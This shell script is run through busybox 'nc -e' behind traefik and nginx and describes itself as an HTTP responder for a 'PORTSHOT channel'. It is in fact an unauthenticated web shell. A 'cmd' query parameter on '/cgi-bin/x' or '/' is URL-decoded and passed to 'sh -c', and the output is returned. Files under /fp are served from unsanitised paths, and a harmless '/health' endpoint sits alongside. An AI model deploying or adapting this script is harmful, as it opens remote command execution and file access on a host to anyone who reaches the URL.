#!/bin/sh
# srv.sh — HTTP responder served through busybox `nc -ll -p 3000 -e /fp/srv.sh`
# (PORTSHOT channel: Host(`<id>.apps.danvan.xyz`) -> traefik -> nginx(:3000,
#  upstream left as an "upgrade" byte pipe) -> this script inside the container).
#
#   GET /cgi-bin/x?cmd=<urlencoded shell>   -> stdout+stderr as container uid
#   GET /<path>                             -> static file from /fp (bind mount)
#   GET /health                             -> "ok"
#
# Speaks HTTP/1.1 so one `nc` instance can serve many sequential requests.

urldec() {
  printf '%s' "$1" | awk '
    BEGIN { hex = "0123456789abcdef"; out = "" }
    { s = $0
      for (i = 1; i <= length(s); i++) {
        c = substr(s, i, 1)
        if (c == "%") {
          hx = tolower(substr(s, i+1, 2))
          n = (index(hex, substr(hx,1,1))-1)*16 + (index(hex, substr(hx,2,1))-1)
          out = out sprintf("%c", n); i += 2
        } else if (c == "+") { out = out " " } else { out = out c }
      }
      print out }'
}

BODY=/tmp/srv.body

while :; do
  IFS= read -r line || exit 0
  case "$line" in
    GET*|HEAD*|POST*) : ;;
    *) continue ;;
  esac
  while IFS= read -r h; do
    h=$(printf '%s' "$h" | tr -d '\r')
    [ -z "$h" ] && break
  done

  meth=$(printf '%s' "$line" | awk '{print $1}')
  path=$(printf '%s' "$line" | awk '{print $2}' | tr -d '\r')
  q=${path%%\?*}
  qs=""
  case "$path" in *\?*) qs=${path#*\?} ;; esac

  case "$q" in
    /cgi-bin/x|/)
      cmd=$(urldec "$(printf '%s' "$qs" | sed -n 's/.*cmd=//p')")
      if [ -z "$cmd" ]; then
        printf 'HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 3\r\n\r\n'
        [ "$meth" = "HEAD" ] || printf 'ok\n'
        continue
      fi
      sh -c "$cmd" > "$BODY" 2>&1
      sz=$(wc -c < "$BODY" | tr -d ' ')
      printf 'HTTP/1.1 200 OK\r\nContent-Type: text/plain; charset=utf-8\r\nContent-Length: %s\r\nCache-Control: no-store\r\n\r\n' "$sz"
      [ "$meth" = "HEAD" ] || cat "$BODY" ;;
    /health)
      printf 'HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 3\r\n\r\n'
      [ "$meth" = "HEAD" ] || printf 'ok\n' ;;
    *)
      f="/fp$q"
      if [ -f "$f" ]; then
        sz=$(wc -c < "$f" | tr -d ' ')
        printf 'HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %s\r\n\r\n' "$sz"
        [ "$meth" = "HEAD" ] || cat "$f"
      else
        printf 'HTTP/1.1 404 Not Found\r\nContent-Type: text/plain\r\nContent-Length: 19\r\n\r\n'
        [ "$meth" = "HEAD" ] || printf '404 page not found'
      fi ;;
  esac
done
